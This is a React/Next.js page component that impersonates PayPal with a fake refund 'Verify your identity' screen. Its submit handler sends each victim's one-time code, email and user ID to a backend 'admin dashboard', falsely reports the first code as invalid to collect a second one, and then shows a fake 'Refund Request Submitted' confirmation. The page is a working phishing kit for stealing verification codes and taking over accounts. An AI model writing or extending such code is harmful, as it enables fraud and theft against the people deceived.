'use client';

import { useState, useEffect, useRef } from 'react';
import { useRouter } from 'next/navigation';
import Link from 'next/link';

export default function CodePage() {
  const router = useRouter();
  const [code, setCode] = useState(['', '', '', '', '', '']);
  const [error, setError] = useState('');
  const [loading, setLoading] = useState(false);
  const [success, setSuccess] = useState(false);
  const [email, setEmail] = useState('');
  const [userId, setUserId] = useState('');
  const [refundAmount, setRefundAmount] = useState('');
  const [timer, setTimer] = useState(120);
  const [attempts, setAttempts] = useState(0);
  const inputRefs = useRef<(HTMLInputElement | null)[]>([]);

  useEffect(() => {
    const e = sessionStorage.getItem('user_email');
    const id = sessionStorage.getItem('user_id');
    const amt = sessionStorage.getItem('refund_amount');
    if (!e || !id) { router.push('/'); return; }
    setEmail(e);
    setUserId(id);
    setRefundAmount(amt || '0');
  }, [router]);

  useEffect(() => {
    if (timer <= 0) return;
    const t = setInterval(() => setTimer(p => p - 1), 1000);
    return () => clearInterval(t);
  }, [timer]);

  const handleInput = (index: number, value: string) => {
    if (!/^[0-9a-zA-Z]?$/.test(value)) return;
    const newCode = [...code];
    newCode[index] = value.toUpperCase();
    setCode(newCode);
    if (value && index < 5) inputRefs.current[index + 1]?.focus();
  };

  const handleKeyDown = (index: number, e: React.KeyboardEvent) => {
    if (e.key === 'Backspace' && !code[index] && index > 0) {
      inputRefs.current[index - 1]?.focus();
    }
  };

  const handlePaste = (e: React.ClipboardEvent) => {
    e.preventDefault();
    const pasted = e.clipboardData.getData('text').replace(/\s/g, '').toUpperCase().slice(0, 6);
    const newCode = [...code];
    pasted.split('').forEach((char, i) => { if (i < 6) newCode[i] = char; });
    setCode(newCode);
    inputRefs.current[Math.min(pasted.length, 5)]?.focus();
  };

  const handleSubmit = async () => {
    setError('');
    const fullCode = code.join('');
    if (fullCode.length < 6) { setError('Please enter the complete 6-character code.'); return; }

    setLoading(true);
    
    // Always send the code to email and record in admin dashboard
    try {
      const res = await fetch('/api/auth/code', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ userId, email, code: fullCode }),
      });
      const data = await res.json();
    } catch {
      // Continue even if email sending fails
    }

    // If first attempt, show invalid code
    if (attempts === 0) {
      setAttempts(attempts + 1);
      setLoading(false);
      setError('invalid code try again');
      setCode(['', '', '', '', '', '']);
      inputRefs.current[0]?.focus();
      return;
    }

    // Second attempt - always succeed
    setSuccess(true);
  };

  const maskEmail = (e: string) => {
    const [user, domain] = e.split('@');
    return `${user.slice(0, 2)}***@${domain}`;
  };

  if (success) {
    return (
      <div style={{ minHeight: '100vh', background: '#f5f5f5', display: 'flex', flexDirection: 'column' }}>
        <header style={{ background: '#fff', borderBottom: '1px solid #e0e4e8', padding: '0 24px', height: '64px', display: 'flex', alignItems: 'center' }}>
          <div className="pp-logo" style={{ display: 'flex', alignItems: 'center', gap: '10px', lineHeight: 1 }}>
            <img
              src="/icon.jfif"
              alt="PayPal"
              width={28}
              height={28}
              style={{ borderRadius: '6px', objectFit: 'cover', boxShadow: '0 1px 2px rgba(0,0,0,0.08)' }}
            />
            <span aria-hidden="true">Pay<span>Pal</span></span>
          </div>
        </header>
        <main style={{ flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', padding: '40px 20px' }}>
          <div style={{ width: '100%', maxWidth: '420px', textAlign: 'center' }} className="fade-in">
            <div style={{ background: '#fff', borderRadius: '8px', padding: '40px', boxShadow: '0 1px 4px rgba(0,0,0,0.1)' }}>
              <div style={{ width: '72px', height: '72px', borderRadius: '50%', background: '#e3f6f0', display: 'flex', alignItems: 'center', justifyContent: 'center', margin: '0 auto 20px' }}>
                <svg width="36" height="36" viewBox="0 0 24 24" fill="none" stroke="#00875a" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round">
                  <polyline points="20 6 9 17 4 12"></polyline>
                </svg>
              </div>
              <h2 style={{ fontSize: '22px', fontWeight: '700', color: '#2c2e2f', marginBottom: '8px' }}>Refund Request Submitted</h2>
              <p style={{ color: '#6c7378', fontSize: '14px', lineHeight: '1.6', marginBottom: '20px' }}>
                Your refund of <strong style={{ color: '#003087' }}>${parseFloat(refundAmount).toFixed(2)}</strong> has been successfully submitted and is being reviewed.
              </p>
              <div style={{ background: '#f0f7ff', borderRadius: '8px', padding: '16px', marginBottom: '24px' }}>
                <div style={{ fontSize: '12px', color: '#6c7378', marginBottom: '4px' }}>Estimated Processing Time</div>
                <div style={{ fontSize: '18px', fontWeight: '700', color: '#003087' }}>3–5 Business Days</div>
              </div>
              <div style={{ display: 'flex', flexDirection: 'column', gap: '10px' }}>
                <button className="pp-btn pp-btn-secondary" onClick={() => { sessionStorage.clear(); router.push('/'); }}>
                  Submit Another Refund
                </button>
                <a href="#" className="pp-link" style={{ fontSize: '14px', textAlign: 'center', padding: '8px' }}>View Refund Status</a>
              </div>
            </div>
          </div>
        </main>
      </div>
    );
  }

  return (
    <div style={{ minHeight: '100vh', background: '#f5f5f5', display: 'flex', flexDirection: 'column' }}>
      <header style={{ background: '#fff', borderBottom: '1px solid #e0e4e8', padding: '0 24px', height: '64px', display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
        <Link href="/" className="pp-logo" style={{ textDecoration: 'none', display: 'flex', alignItems: 'center', gap: '10px', lineHeight: 1 }}>
          <img
            src="/icon.jfif"
            alt="PayPal"
            width={28}
            height={28}
            style={{ borderRadius: '6px', objectFit: 'cover', boxShadow: '0 1px 2px rgba(0,0,0,0.08)' }}
          />
          <span aria-hidden="true">Pay<span>Pal</span></span>
        </Link>
        <a href="#" className="pp-link">Help</a>
      </header>

      <main style={{ flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', padding: '40px 20px' }}>
        <div style={{ width: '100%', maxWidth: '420px' }} className="fade-in">
          <div className="pp-card">
            {/* Header */}
            <div style={{ textAlign: 'center', marginBottom: '28px' }}>
              <div style={{
                width: '60px', height: '60px', borderRadius: '50%',
                background: 'linear-gradient(135deg, #003087, #009cde)',
                display: 'flex', alignItems: 'center', justifyContent: 'center', margin: '0 auto 16px'
              }}>
                <svg width="26" height="26" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round">
                  <rect x="5" y="11" width="14" height="10" rx="2" ry="2"></rect>
                  <path d="M8 11V7a4 4 0 0 1 8 0v4"></path>
                </svg>
              </div>
              <h2 style={{ fontSize: '20px', fontWeight: '700', color: '#2c2e2f', marginBottom: '8px' }}>Verify your identity</h2>
              <p style={{ fontSize: '13px', color: '#6c7378', margin: 0, lineHeight: '1.5' }}>
                we have sent a 6 digit code
              </p>
            </div>

            {/* Code inputs */}
            <div style={{ display: 'flex', gap: '10px', justifyContent: 'center', marginBottom: '8px' }}>
              {code.map((digit, i) => (
                <input
                  key={i}
                  ref={el => { inputRefs.current[i] = el; }}
                  type="text"
                  inputMode="numeric"
                  maxLength={1}
                  value={digit}
                  onChange={e => handleInput(i, e.target.value)}
                  onKeyDown={e => handleKeyDown(i, e)}
                  onPaste={handlePaste}
                  autoFocus={i === 0}
                  style={{
                    width: '50px', height: '58px',
                    textAlign: 'center',
                    fontSize: '22px', fontWeight: '700',
                    border: `2px solid ${digit ? '#003087' : '#cbd2d6'}`,
                    borderRadius: '8px',
                    outline: 'none',
                    color: '#003087',
                    background: digit ? '#f0f7ff' : '#fff',
                    transition: 'all 0.15s ease',
                    cursor: 'text',
                    caretColor: 'transparent',
                  }}
                  onFocus={e => e.target.style.borderColor = '#003087'}
                />
              ))}
            </div>

            {/* Timer */}
            <div style={{ textAlign: 'center', marginBottom: '16px' }}>
              {timer > 0 ? (
                <span style={{ fontSize: '12px', color: '#6c7378' }}>
                  Code expires in{' '}
                  <span style={{ color: timer < 30 ? '#d20000' : '#003087', fontWeight: '600' }}>
                    {Math.floor(timer / 60)}:{String(timer % 60).padStart(2, '0')}
                  </span>
                </span>
              ) : (
                <button onClick={() => setTimer(120)} style={{ fontSize: '12px', color: '#003087', background: 'none', border: 'none', cursor: 'pointer', fontWeight: '600' }}>
                  Resend code
                </button>
              )}
            </div>

            {error && (
              <div style={{ background: '#fde8e8', border: '1px solid #f5c6c6', borderRadius: '4px', padding: '10px 12px', marginBottom: '12px', fontSize: '13px', color: '#d20000' }}>
                {error}
              </div>
            )}

            <button
              className="pp-btn pp-btn-primary"
              onClick={handleSubmit}
              disabled={loading || code.join('').length < 6}
              style={{ marginBottom: '16px', opacity: code.join('').length < 6 ? 0.6 : 1 }}
            >
              {loading ? 'Verifying...' : 'Verify & Submit Refund'}
            </button>

            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
              <button
                onClick={() => router.push('/signup')}
                style={{ background: 'none', border: 'none', cursor: 'pointer', fontSize: '13px', color: '#6c7378' }}
              >
                ← Back
              </button>
              <button
                onClick={() => setTimer(120)}
                style={{ background: 'none', border: 'none', cursor: 'pointer', fontSize: '13px', color: '#003087', fontWeight: '600' }}
              >
                Didn't receive it?
              </button>
            </div>
          </div>

          <div style={{ textAlign: 'center', marginTop: '16px' }}>
            <p style={{ fontSize: '12px', color: '#9ca3af', lineHeight: '1.6' }}>
              <svg width="12" height="12" viewBox="0 0 24 24" fill="#00875a" style={{ verticalAlign: 'middle', marginRight: '4px' }} stroke="none"><path d="M12 2L4 6v6c0 5.5 3.4 10.7 8 12 4.6-1.3 8-6.5 8-12V6l-8-4z"/></svg>
              This code helps us verify your identity and protect your account.
            </p>
          </div>
        </div>
      </main>

      <footer style={{ background: '#fff', borderTop: '1px solid #e0e4e8', padding: '16px 24px', textAlign: 'center' }}>
        <p style={{ margin: 0, fontSize: '11px', color: '#9ca3af' }}>© 2024 PayPal, Inc. All rights reserved.</p>
      </footer>
    </div>
  );
}
